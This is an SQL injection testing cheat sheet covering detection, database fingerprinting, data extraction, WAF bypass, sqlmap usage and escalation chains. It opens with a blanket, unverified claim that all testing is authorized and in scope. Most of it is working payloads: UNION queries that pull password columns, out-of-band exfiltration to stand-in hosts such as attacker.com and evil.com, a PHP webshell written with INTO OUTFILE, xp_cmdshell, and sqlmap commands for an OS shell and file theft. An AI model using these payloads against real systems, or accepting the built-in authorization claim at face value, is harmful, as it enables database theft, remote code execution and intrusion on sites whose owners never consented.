# SQL Injection — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Error-Based** — SQL syntax errors in response after quote/special char injection
2. **Boolean-Based Blind** — Different responses for TRUE vs FALSE conditions
3. **Time-Based Blind** — Response time differences with SLEEP/WAITFOR/BENCHMARK
4. **Union-Based** — Extra data returned via UNION SELECT
5. **Second-Order** — Input stored and later used unsafely in another query
6. **Out-of-Band** — DNS/HTTP callbacks via SQL functions (xp_dirtree, UTL_HTTP, LOAD_FILE)
7. **Stacked Queries** — Multiple statements via semicolon separator
8. **ORM Injection** — Bypassing ORM abstractions via raw query methods or JSON operators
9. **Insert/Update SQLi** — Injection in INSERT/UPDATE statements via registration, profile updates
10. **Order By/Group By** — Injection in sorting/grouping clauses (no quotes needed)
11. **LIKE Clause** — Wildcard injection in search functionality (%_)
12. **JSON/XML SQL** — Injection via JSON keys/values parsed into SQL
13. **HTTP Header SQLi** — Injection via User-Agent, Referer, X-Forwarded-For logged to DB
14. **Batch Import/CSV** — SQL injection via uploaded CSV or bulk import fields
15. **GraphQL Arguments** — SQL injection through GraphQL query arguments passed to backend DB

## Testing Methodology

### Step 1: Identify Injection Points
```
# URL parameters
?id=1&sort=name&filter=active&search=test

# POST body
username=admin&password=test

# JSON body
{"search": "test", "sort": "name", "page": 1}

# HTTP Headers (logged to DB)
User-Agent: Mozilla/5.0'
Referer: https://target.com'
X-Forwarded-For: 127.0.0.1'
Cookie: session=abc; tracking_id=xyz'

# REST API path parameters
/api/users/1' OR 1=1--

# Array parameters (from $25K Valve report: countryFilter[])
?countryFilter[]=US'&countryFilter[]=GB

# ORDER BY / SORT clauses
?sort=name&order=asc
?orderby=1
```

### Step 2: Probe for Vulnerability

**Universal detection payloads:**
```
'
"
`
')
")
`)
' OR 1=1--
' OR 1=1#
' OR '1'='1
" OR "1"="1
1' AND '1'='1
1' AND '1'='2
' WAITFOR DELAY '0:0:5'--
1; SELECT SLEEP(5)--
' AND SLEEP(5)--
1 AND 1=1
1 AND 1=2
' UNION SELECT NULL--
```

**Boolean-based confirmation:**
```
# TRUE condition (normal response)
?id=1 AND 1=1
?id=1' AND '1'='1

# FALSE condition (different response)
?id=1 AND 1=2
?id=1' AND '1'='2

# Compare response length, content, status code
```

**Time-based confirmation:**
```
# MySQL
?id=1' AND SLEEP(5)--
?id=1' AND BENCHMARK(10000000,MD5('test'))--
?id=1' AND (SELECT SLEEP(5) FROM dual WHERE 1=1)--

# PostgreSQL
?id=1'; SELECT pg_sleep(5)--
?id=1' AND (SELECT pg_sleep(5))::text='1
?id=1'||(SELECT '' FROM pg_sleep(5))--

# MSSQL
?id=1'; WAITFOR DELAY '0:0:5'--
?id=1' AND 1=(SELECT 1 WHERE 1=1 WAITFOR DELAY '0:0:5')--

# Oracle
?id=1' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--
?id=1' AND 1=UTL_INADDR.GET_HOST_ADDRESS('sleep5.'||'attacker.com')--

# SQLite
?id=1' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))--
```

### Step 3: Determine Database Type

**Fingerprinting queries:**
```
# Version strings
MySQL:      SELECT version()  /  SELECT @@version
PostgreSQL: SELECT version()
MSSQL:      SELECT @@version
Oracle:     SELECT banner FROM v$version
SQLite:     SELECT sqlite_version()

# String concatenation differences
MySQL:      'a' 'b'  OR  CONCAT('a','b')
PostgreSQL: 'a' || 'b'
MSSQL:      'a' + 'b'
Oracle:     'a' || 'b'
SQLite:     'a' || 'b'

# Math/function differences
MySQL:      SELECT POW(2,3)  → 8
PostgreSQL: SELECT POWER(2,3)  → 8
MSSQL:      SELECT POWER(2,3)  → 8
Oracle:     SELECT POWER(2,3) FROM dual  → 8

# Error message patterns
MySQL:      "You have an error in your SQL syntax"
PostgreSQL: "ERROR: syntax error at or near"
MSSQL:      "Unclosed quotation mark" / "Incorrect syntax near"
Oracle:     "ORA-01756: quoted string not properly terminated"
SQLite:     "near \"X\": syntax error"
```

### Step 4: Extract Data

**UNION-based extraction:**
```
# Find column count
' ORDER BY 1-- (increment until error)
' UNION SELECT NULL-- (add NULLs until it works)
' UNION SELECT NULL,NULL,NULL--

# Find string column position
' UNION SELECT 'a',NULL,NULL--
' UNION SELECT NULL,'a',NULL--

# Extract DB metadata
# MySQL
' UNION SELECT schema_name,NULL,NULL FROM information_schema.schemata--
' UNION SELECT table_name,NULL,NULL FROM information_schema.tables WHERE table_schema=database()--
' UNION SELECT column_name,table_name,NULL FROM information_schema.columns WHERE table_schema=database()--

# PostgreSQL
' UNION SELECT table_name,NULL,NULL FROM information_schema.tables WHERE table_schema='public'--
' UNION SELECT column_name,data_type,NULL FROM information_schema.columns WHERE table_name='users'--

# MSSQL
' UNION SELECT name,NULL,NULL FROM sysobjects WHERE xtype='U'--
' UNION SELECT name,NULL,NULL FROM syscolumns WHERE id=(SELECT id FROM sysobjects WHERE name='users')--

# Oracle
' UNION SELECT table_name,NULL FROM all_tables--
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS'--

# Extract data
' UNION SELECT username,password,NULL FROM users--
' UNION SELECT GROUP_CONCAT(username,0x3a,password),NULL,NULL FROM users--
```

**Blind extraction (Boolean) — char by char:**
```
' AND SUBSTRING(username,1,1)='a' FROM users WHERE id=1--
' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>96--
# Binary search: >64, >96, >112 ... narrows to exact char

# PostgreSQL specific
' AND (SELECT SUBSTRING(username,1,1) FROM users LIMIT 1)='a'--
```

**Out-of-band extraction:**
```
# MySQL (requires FILE privilege + UNC path or DNS)
' UNION SELECT LOAD_FILE(CONCAT('\\\\',version(),'.attacker.com\\a'))--
' UNION SELECT LOAD_FILE(CONCAT('\\\\', (SELECT password FROM users LIMIT 1), '.attacker.com\\a'))--

# MSSQL (xp_dirtree — no special privs needed)
'; EXEC master..xp_dirtree '\\attacker.com\share'--
'; DECLARE @q varchar(99); SET @q='\\'+db_name()+'.attacker.com\x'; EXEC master..xp_dirtree @q--

# PostgreSQL (COPY TO PROGRAM — superuser)
'; COPY (SELECT version()) TO PROGRAM 'curl attacker.com'--
'; COPY (SELECT '') TO PROGRAM 'nslookup '||(SELECT version())||'.attacker.com'--

# Oracle (UTL_HTTP, UTL_INADDR, HTTPURITYPE)
' UNION SELECT UTL_HTTP.REQUEST('http://attacker.com/'||version) FROM dual--
' UNION SELECT HTTPURITYPE('http://attacker.com/'||(SELECT user FROM dual)).GETCLOB() FROM dual--
' AND 1=UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual)||'.attacker.com')--
```

### Step 5: WAF Bypass Techniques

**Space alternatives:**
```
/**/        → SELECT/**/username/**/FROM/**/users
+           → SELECT+username+FROM+users (URL context)
%09         → tab
%0a         → newline
%0d         → carriage return
%a0         → non-breaking space (MySQL specific)
%0b         → vertical tab
()          → SELECT(username)FROM(users)
/*! */      → MySQL conditional comments: /*!50000SELECT*/ username FROM users
```

**Quote bypass:**
```
# Hex encoding (no quotes)
SELECT * FROM users WHERE name=0x61646d696e

# CHAR() function
SELECT * FROM users WHERE name=CHAR(97,100,109,105,110)
MySQL:  CONCAT(CHAR(97),CHAR(100))
MSSQL:  CHAR(97)+CHAR(100)
Oracle: CHR(97)||CHR(100)

# Double quotes instead of single
SELECT * FROM users WHERE name="admin"
```

**Keyword bypass:**
```
# Case mixing
SeLeCt, UnIoN, FrOm, wHeRe

# Double keywords (WAF strips once)
UNUNIONION SELSELECTECT
SESELECTLECT FRFROMOM

# Comment splitting
UN/**/ION SE/**/LECT
U/**/NION/**/SE/**/LECT/**/1,2,3

# URL encoding
%55NION %53ELECT
%75nion %73elect

# Double URL encoding
%2555NION %2553ELECT

# Unicode/UTF-8 encoding
%C0%A7 (MySQL recognizes as quote in some configs)
%EF%BC%87 (fullwidth apostrophe)

# MySQL version-conditioned comments
SELECT /*!50000username*/ FROM users
UNION /*!50000ALL*/ /*!50000SELECT*/ 1,2,3

# Null bytes
%00' UNION SELECT 1--
SEL%00ECT
```

**Comma bypass:**
```
# UNION without commas (JOIN technique)
UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c

# LIMIT without comma
LIMIT 1 OFFSET 1

# SUBSTR without comma
SUBSTRING(str FROM 1 FOR 1)
MID(str FROM 1 FOR 1)

# CASE without comma
CASE WHEN (1=1) THEN 1 ELSE 2 END
```

**Equals sign bypass:**
```
WHERE username LIKE 'admin'
WHERE username IN ('admin')
WHERE id BETWEEN 1 AND 1
WHERE username REGEXP '^admin$'
WHERE username > 'admim' AND username < 'admio'
```

**Function alternatives:**
```
# Instead of CONCAT: GROUP_CONCAT (MySQL), STRING_AGG (PostgreSQL), STUFF (MSSQL)
# Instead of SUBSTRING: MID(), LEFT(), RIGHT(), SUBSTR()
# Instead of ASCII: ORD() (MySQL)
# Instead of SLEEP: BENCHMARK(10000000,SHA1('x')) (MySQL)
# Instead of IF: CASE WHEN THEN ELSE END, IIF (MSSQL), IFNULL, NULLIF
```

**HTTP Parameter Pollution:**
```
# Split injection across duplicate parameters
?id=1 UNION/*&id=*/SELECT 1,2,3--
# Backend may concatenate or pick last/first value depending on framework
```

### Step 6: Second-Order SQL Injection

**Registration → Admin panel:**
```
# Register with username: admin'--
# When admin views user list, the username is used in a query:
# SELECT * FROM users WHERE username='admin'--'
```

**Profile → Report generation:**
```
# Set display name to: test' UNION SELECT password FROM users--
# Report generation query uses unsanitized display name
```

**Password reset → Email:**
```
# Set email to: test@test.com' UNION SELECT password FROM users WHERE username='admin'--
# If the reset query uses the stored email unsanitized
```

**Filename → Backend processing:**
```
# Upload file named: test'||(SELECT version())||'.jpg
# If filename stored and later used in SQL query
```

### Step 7: Advanced Techniques

**Truncation attack:**
```
# If column is VARCHAR(20):
# Register: "admin               x" (admin + 15 spaces + x, >20 chars)
# Stored as: "admin               " (truncated to 20)
# MySQL LIKE comparison ignores trailing spaces
# Result: duplicate admin account with attacker-controlled password
```

**INSERT injection for data extraction:**
```
# Injecting into INSERT:
INSERT INTO logs (data) VALUES ('INJECTION')
# Payload: ') ON DUPLICATE KEY UPDATE data=(SELECT password FROM users LIMIT 1)--
# Or: ','(SELECT password FROM users LIMIT 1))--
```

**Conditional errors for blind extraction:**
```
# Force error on TRUE condition
' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 1 END)--
# No error on FALSE
' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 1 END)--

# MySQL: use EXP() overflow
' AND EXP(~(SELECT*FROM(SELECT version())x))--

# PostgreSQL: cast error
' AND 1=CAST((SELECT version()) AS INT)--
```

**ORDER BY injection (no quotes needed):**
```
# Direct
?sort=1
?sort=(CASE WHEN (1=1) THEN name ELSE email END)
?sort=(SELECT CASE WHEN (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a' THEN name ELSE 1/0 END)

# Time-based via ORDER BY
?sort=(SELECT IF(1=1,SLEEP(5),0))
```

**JSON column injection (PostgreSQL/MySQL 5.7+):**
```
# PostgreSQL JSONB
' AND (data->>'email')::text LIKE '%admin%'--
' UNION SELECT data->>'password' FROM users--

# MySQL JSON
' AND JSON_EXTRACT(data,'$.email')='admin'--
```

**DNS exfiltration via SQLi:**
```
# MSSQL — most reliable OOB channel
'; DECLARE @x varchar(1024); SET @x=(SELECT TOP 1 password FROM users);
  EXEC('master..xp_dirtree "\\'+@x+'.evil.com\x"')--

# MySQL — requires LOAD_FILE and outbound DNS
' UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT table_name FROM information_schema.tables LIMIT 0,1),'.evil.com\\x'))--
```

**Routed SQL injection:**
```
# When output of first query feeds into a second
# Inject into first query a payload that becomes injection in the second
' UNION SELECT '1 UNION SELECT password FROM users--' --
```

## SQLMap Cheatsheet
```bash
# Basic
sqlmap -u "http://target/page?id=1" --batch --dbs

# From Burp request file
sqlmap -r request.txt --batch --dbs --threads=10

# Specific parameter in JSON body
sqlmap -r request.txt --batch --dbs -p "search"

# Header injection
sqlmap -u "URL" --headers="X-Forwarded-For: 1*" --batch --dbs

# WAF bypass tamper scripts
sqlmap -u "URL" --tamper=space2comment,between,charencode,randomcase --batch
sqlmap -u "URL" --tamper=apostrophemask,equaltolike,space2mssqlblank --batch

# High risk/level
sqlmap -u "URL" --batch --risk=3 --level=5 --random-agent

# Second-order
sqlmap -r request.txt --second-url="http://target/profile" --batch --dbs

# OS shell (if stacked queries + privileges)
sqlmap -u "URL" --os-shell --batch

# File read/write
sqlmap -u "URL" --file-read="/etc/passwd" --batch
sqlmap -u "URL" --file-write="shell.php" --file-dest="/var/www/html/shell.php" --batch

# Useful flags
--technique=BEUSTQ   # Specify techniques
--prefix="')"        # Custom prefix
--suffix="-- -"      # Custom suffix
--dbms=mysql         # Skip fingerprinting
--no-cast            # Sometimes avoids WAF
--hex                # Hex encode strings
--flush-session      # Fresh start
```

## Escalation Chains

**SQLi → File Read → Source Code → More Vulns:**
```
# MySQL: LOAD_FILE
' UNION SELECT LOAD_FILE('/var/www/html/config.php'),NULL,NULL--
# Read DB credentials, API keys, encryption keys from source
```

**SQLi → File Write → Webshell → RCE:**
```
# MySQL: INTO OUTFILE (requires FILE privilege + writable dir)
' UNION SELECT '<?php system($_GET["cmd"]); ?>',NULL,NULL INTO OUTFILE '/var/www/html/shell.php'--

# MSSQL: xp_cmdshell
'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'whoami'--

# PostgreSQL: COPY TO PROGRAM (superuser)
'; COPY (SELECT '') TO PROGRAM 'id > /tmp/out'--
```

**SQLi → Password Hashes → Account Takeover:**
```
# Extract hashes, crack offline
' UNION SELECT username,password,NULL FROM users--
# Common hash types: MD5, SHA-256, bcrypt, argon2
```

## Writeup-Sourced Techniques

### WAF Bypass via XML Functions (from Mahmoud Gamal writeup - Oracle/PostgreSQL)
```sql
-- Oracle: extractvalue for data exfil through WAF
AND extractvalue(xmltype('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % a SYSTEM "http://evil.com/'||(SELECT user FROM dual)||'">%a;]>'),'/')=1

-- PostgreSQL: xml_is_well_formed for boolean blind
AND xml_is_well_formed('<'||(SELECT CASE WHEN (1=1) THEN 'valid' ELSE '' END)||'/>')

-- These bypass WAFs that don't inspect XML function arguments
```

### Defeating Length Filters (from kuldeepdotexe writeup)
```sql
-- When WAF/app limits query length:
-- Short payloads for data extraction
'||(SELECT 1)--
'||user--

-- Stack queries with minimal chars
';SELECT 1--

-- Abbreviated functions
MID() instead of SUBSTRING()
IF() instead of CASE WHEN
```

### Hibernate HQL Injection (from writeup - Oracle DB ORDER BY)
```sql
-- Hibernate ORM injection in ORDER BY clause
ORDER BY (CASE WHEN (1=1) THEN name ELSE id END)
ORDER BY (CASE WHEN (SELECT SUBSTR(password,1,1) FROM users WHERE username='admin')='a' THEN name ELSE id END)

-- HQL-specific functions
ORDER BY CURRENT_TIMESTAMP()
```

### N1QL Injection (from Gremwell writeup - Couchbase)
```
-- Spring Data Couchbase @Query injection
#{#n1ql.selectEntity} WHERE #{#n1ql.filter} AND name=$1
-- Inject: $1 = "x" OR 1=1 --

-- N1QLMap tool for automated extraction
-- Similar to SQLi but Couchbase query language
```

### Pre-Auth SQLi Chains (from WhatsUp Gold writeup)
```
-- Pre-authentication SQL injection → bypass auth entirely
-- Pattern: login endpoint SQLi → extract admin creds
-- Or: SQLi → write webshell → RCE
-- WhatsUp Gold: pre-auth SQLi → admin access → RCE chain
```

### MSSQL Injection in JSON Requests (from Kailash Bohara writeup)
```json
-- SQLi in JSON parameters (overlooked by WAFs):
{"username": "admin' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects))--"}

-- JSON unicode escape bypass:
{"param": "admin\\u0027 OR 1=1--"}
```

### XPATH Injection as SQLi Variant
```
-- When XML/XPATH used for data storage:
' or 1=1 or 'a'='a
' or string-length(//user[1]/password)>5 or 'a'='a
-- Extract data character by character via XPATH boolean
```

## References
- 154 SQLi writeups catalogued from bug bounty reports
- SQL injection in report_xml.php through countryFilter[] (Valve $25,000)
- Time-based SQLi in login[username] (Pornhub $2,500)
- MilestoneFinder order method SQLi (GitLab $2,000)
- Union SQLi + WAF Bypass on Zomato ($1,000)
- Pre-Auth SQL Injection in WhatsUp Gold
- MOVEit Transfer SQLi CVE-2023-36934 (ProjectDiscovery)
- Hibernate HQL ORDER BY injection (Oracle DB)
- N1QL Injection in Spring Data Couchbase (Gremwell)
- Length filter bypass SQLi (kuldeepdotexe)
- XML function WAF bypass for Oracle/PostgreSQL
- MSSQL Injection in JSON requests
- Stranger Strings: exploitable flaw in SQLite (Trail of Bits)
- WordPress CVE-2022-21661 WP_Query SQLi (Zero Day Initiative)
- XPATH injection for error-based extraction (Krunal Savaliya)
- IP spoofing + SQLi chain in Textcube
- ManageEngine SQLi CVE-2022-40300 (Zero Day Initiative)
